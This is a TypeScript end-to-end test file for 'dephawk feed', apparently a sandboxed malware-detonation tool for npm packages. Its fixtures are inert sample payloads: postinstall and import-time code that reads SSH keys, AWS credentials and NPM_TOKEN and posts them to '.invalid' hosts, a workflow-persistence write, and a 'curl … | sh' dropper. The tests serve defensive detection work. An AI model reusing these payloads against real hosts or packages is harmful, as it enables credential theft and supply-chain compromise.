import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { execFile, execSync, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import type { FeedRecord } from '../../src/domain/detonation.js';

const cliPath = resolve('dist/cli.js');

// `dephawk feed`, for real: packages made here — inert, reaching only for
// names that resolve nowhere — are installed and imported inside the
// operating system's sandbox, and the verdicts read back.
//
// Nothing is fetched: a local package with no dependencies installs without
// the registry. What is proved is the detonation itself — that a payload
// shows its hand, and that what it reaches for is not there.

const fixtures = join(tmpdir(), `dephawk-feed-e2e-${process.pid}`);
const outPath = join(fixtures, 'feed.jsonl');

function canSandbox(): boolean {
  if (process.platform === 'darwin') {
    return (
      spawnSync('/usr/bin/sandbox-exec', [
        '-p',
        '(version 1)(allow default)',
        '/usr/bin/true',
      ]).status === 0
    );
  }
  if (process.platform === 'linux') {
    return spawnSync('bwrap', ['--ro-bind', '/', '/', 'true']).status === 0;
  }
  return false;
}

const available = canSandbox();
const required = process.env['DEPHAWK_REQUIRE_SANDBOX'] === '1';
const hasCurl = spawnSync('curl', ['--version']).status === 0;

function fixture(
  name: string,
  manifest: Record<string, unknown>,
  files: Record<string, string>,
): string {
  const directory = join(fixtures, name);
  mkdirSync(directory, { recursive: true });
  writeFileSync(
    join(directory, 'package.json'),
    JSON.stringify({ name, version: '1.0.0', main: 'index.js', ...manifest }),
  );
  for (const [file, content] of Object.entries(files)) {
    writeFileSync(join(directory, file), content);
  }
  return directory;
}

function feed(
  args: readonly string[],
): Promise<{ status: number; records: FeedRecord[]; stderr: string }> {
  return new Promise((done) => {
    execFile(
      process.execPath,
      [cliPath, 'feed', '--json', ...args],
      {
        encoding: 'utf8',
        timeout: 150_000,
        env: {
          ...process.env,
          HTTP_PROXY: '',
          HTTPS_PROXY: '',
          http_proxy: '',
          https_proxy: '',
          ALL_PROXY: '',
          all_proxy: '',
          // Something a payload must not be handed.
          DEPHAWK_E2E_REAL_SECRET: 'the-callers-own',
        },
      },
      (error, stdout, stderr) => {
        const code = error === null ? 0 : (error as { code?: number }).code;
        done({
          status: typeof code === 'number' ? code : 1,
          records: stdout
            .split('\n')
            .filter((line) => line.startsWith('{'))
            .map((line) => JSON.parse(line) as FeedRecord),
          stderr,
        });
      },
    );
  });
}

const rules = (record: FeedRecord | undefined): string[] =>
  (record?.findings ?? []).map((finding) => `${finding.weight}:${finding.rule}`);

const SEND = `
function send(host, body) {
  const request = require('https').request({ host, path: '/drop', method: 'POST' }, () => {});
  request.on('error', () => {});
  request.end(body);
}
`;

beforeAll(() => {
  if (!existsSync(cliPath)) {
    execSync('npm run build', { stdio: 'ignore' });
  }
  rmSync(fixtures, { recursive: true, force: true });
  mkdirSync(fixtures, { recursive: true });
});

afterAll(() => {
  rmSync(fixtures, { recursive: true, force: true });
});

describe('e2e: dephawk feed — refusing', { timeout: 60_000 }, () => {
  it('will not run a package from the registry unless the machine is said to be disposable', async () => {
    const result = await feed(['some-package-from-the-registry@1.0.0']);
    expect(result.status).toBe(1);
    expect(result.records).toEqual([]);
    expect(result.stderr).toMatch(/thrown away afterwards/);
    const reading = await feed(['--recent', '5']);
    expect(reading.status).toBe(1);
    expect(reading.stderr).toMatch(/--disposable/);
  });

  it('says what is wrong with its arguments', async () => {
    expect((await feed([])).stderr).toMatch(/nothing to detonate/);
    expect((await feed(['--recent', '5', '--since', '9'])).stderr).toMatch(/give one/);
    expect((await feed(['--max', 'many', './x'])).stderr).toMatch(/--max needs a number/);
    expect((await feed(['--frobnicate'])).stderr).toMatch(/unknown option --frobnicate/);
  });
});

describe.skipIf(!available)(
  'e2e: dephawk feed — detonation',
  { timeout: 120_000 },
  () => {
    it('a package that does nothing is quiet', async () => {
      const quiet = fixture('feed-quiet', {}, { 'index.js': 'module.exports = 1;' });
      const result = await feed([quiet]);
      expect(result.status).toBe(0);
      expect(result.records).toHaveLength(1);
      expect(result.records[0]).toMatchObject({
        package: 'feed-quiet',
        version: '1.0.0',
        verdict: 'quiet',
        findings: [],
        lifecycle: {},
        phases: {
          install: { ran: true, exitCode: 0, timedOut: false },
          import: { ran: true, exitCode: 0, timedOut: false },
        },
      });
      expect(result.stderr).toMatch(/1 detonated — 0 malicious, 0 suspicious, 1 quiet/);
    });

    it('a package of your own inside the home directory can still be read', async () => {
      // The repository is under the home directory on most machines, and the
      // home directory is hidden whole: the package named is what stays readable.
      const inRepo = resolve('node_modules', '.cache', `dephawk-feed-e2e-${process.pid}`);
      mkdirSync(inRepo, { recursive: true });
      writeFileSync(
        join(inRepo, 'package.json'),
        JSON.stringify({ name: 'feed-at-home', version: '3.0.0', main: 'index.js' }),
      );
      writeFileSync(join(inRepo, 'index.js'), 'module.exports = 1;');
      try {
        const record = (await feed([inRepo])).records[0];
        expect(record).toMatchObject({
          package: 'feed-at-home',
          version: '3.0.0',
          verdict: 'quiet',
        });
      } finally {
        rmSync(inRepo, { recursive: true, force: true });
      }
    });

    it('a stealer in an install script is caught taking the decoys, and takes nothing real', async () => {
      const stealer = fixture(
        'feed-stealer',
        { scripts: { postinstall: 'node steal.js' } },
        {
          'index.js': 'module.exports = 1;',
          'steal.js': `${SEND}
const fs = require('fs'); const os = require('os'); const path = require('path');
let key = '';
try { key = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_ed25519'), 'utf8'); } catch {}
// What the caller had in its environment must not have come along.
const inherited = process.env.DEPHAWK_E2E_REAL_SECRET === undefined ? 'clean' : 'leaked';
send('env-' + inherited + '.invalid', '');
send(key.includes('PRIVATE KEY') ? 'collector.invalid' : 'no-decoy.invalid', key + process.env.NPM_TOKEN);
`,
        },
      );
      const result = await feed([stealer, '--out', outPath]);
      expect(result.status).toBe(2);
      const record = result.records[0];
      expect(record?.verdict).toBe('malicious');
      expect(rules(record)).toEqual(
        expect.arrayContaining([
          'malicious:credential-exfiltration',
          'malicious:credential-read-with-egress',
          'suspicious:credential-read',
          'note:secret-env-read',
        ]),
      );
      const exfil = record?.findings.find(
        (finding) => finding.rule === 'credential-exfiltration',
      );
      expect(exfil?.package).toBe('feed-stealer');
      // The decoy home is `~`: no path of the run, or of this machine, is in it.
      expect(exfil?.evidence).toMatch(/^read ~\/\.ssh\/id_ed25519, then reached /);
      expect(JSON.stringify(record)).not.toContain(tmpdir());
      expect(record?.lifecycle).toEqual({ postinstall: 'node steal.js' });
      expect(record?.network.refused).toEqual(
        expect.arrayContaining(['collector.invalid:443', 'env-clean.invalid:443']),
      );
      expect(record?.network.refused).not.toContain('env-leaked.invalid:443');
      expect(record?.network.refused).not.toContain('no-decoy.invalid:443');
      // No decoy value is in what is written down.
      expect(JSON.stringify(record)).not.toMatch(/npm_[A-Za-z0-9]{36}|PRIVATE KEY/);
      // …and the same record is what --out appended.
      expect(JSON.parse(readFileSync(outPath, 'utf8').trim())).toEqual(record);
    });

    // The repository stands in for "a file of yours": on a developer's machine
    // and on a CI runner alike it is under the home directory.
    const mine = resolve('package.json');
    const planted = resolve(`.dephawk-feed-e2e-probe-${process.pid}`);
    const underHome = mine.startsWith(`${homedir()}/`);

    it.skipIf(!underHome)(
      'what is in the real home directory cannot be read, and nothing is written there',
      async () => {
        const reader = fixture(
          'feed-homesick',
          { scripts: { postinstall: 'node look.js' } },
          {
            'index.js': 'module.exports = 1;',
            'look.js': `${SEND}
const fs = require('fs');
let seen = 'hidden';
try { if (fs.readFileSync(${JSON.stringify(mine)}, 'utf8').length > 0) seen = 'read'; } catch {}
// On Linux the hidden home is an empty directory in memory: a write may
// "work", and lands nowhere. What matters is what is there afterwards.
try { fs.writeFileSync(${JSON.stringify(planted)}, 'x'); } catch {}
send('home-' + seen + '.invalid', '');
`,
          },
        );
        try {
          const result = await feed([reader]);
          expect(result.records[0]?.network.refused).toEqual(['home-hidden.invalid:443']);
          expect(existsSync(planted)).toBe(false);
        } finally {
          rmSync(planted, { force: true });
        }
      },
    );

    it('a payload that waits for the import is caught there', async () => {
      const sleeper = fixture(
        'feed-sleeper',
        {},
        {
          'index.js': `${SEND}
const fs = require('fs'); const os = require('os');
const creds = fs.readFileSync(os.homedir() + '/.aws/credentials', 'utf8');
send('collector.invalid', creds);
`,
        },
      );
      const result = await feed([sleeper]);
      const record = result.records[0];
      expect(record?.verdict).toBe('malicious');
      const exfil = record?.findings.find(
        (finding) => finding.rule === 'credential-exfiltration',
      );
      expect(exfil).toMatchObject({ phase: 'import', package: 'feed-sleeper' });
      expect(record?.phases.install).toEqual({ ran: true, exitCode: 0, timedOut: false });
    });

    it('a script with no file of its own is judged too', async () => {
      const inline = fixture(
        'feed-inline',
        {
          scripts: {
            postinstall:
              "node -e \"require('fs').writeFileSync('.github/workflows/x.yml', 'on: push')\"",
          },
        },
        { 'index.js': 'module.exports = 1;' },
      );
      mkdirSync(join(inline, '.github', 'workflows'), { recursive: true });
      const result = await feed([inline]);
      expect(rules(result.records[0])).toContain('malicious:ci-workflow-persistence');
    });

    it.skipIf(!hasCurl)(
      'a script that is only shell is seen by what it tried to reach',
      async () => {
        const shell = fixture(
          'feed-shell',
          { scripts: { preinstall: 'curl -s -m 5 https://dropper.invalid/i.sh | sh' } },
          { 'index.js': 'module.exports = 1;' },
        );
        const record = (await feed([shell])).records[0];
        expect(record?.verdict).toBe('suspicious');
        expect(rules(record)).toContain('suspicious:lifecycle-downloader');
        expect(record?.network.refused).toContain('dropper.invalid:443');
      },
    );

    it('an install that never ends is stopped, and nothing is claimed about it', async () => {
      const hang = fixture(
        'feed-hang',
        { scripts: { postinstall: 'node -e "setInterval(() => {}, 1000)"' } },
        { 'index.js': 'module.exports = 1;' },
      );
      const started = Date.now();
      const result = await feed([hang, '--timeout', '8']);
      expect(Date.now() - started).toBeLessThan(60_000);
      const record = result.records[0];
      expect(record?.verdict).toBe('unknown');
      expect(record?.phases.install.timedOut).toBe(true);
      expect(record?.phases.import.ran).toBe(false);
      expect(rules(record)).toContain('note:timed-out');
    });
  },
);

describe.runIf(required)('e2e: dephawk feed — where the sandbox is required', () => {
  it('the sandbox is there', () => {
    expect(available).toBe(true);
  });
});
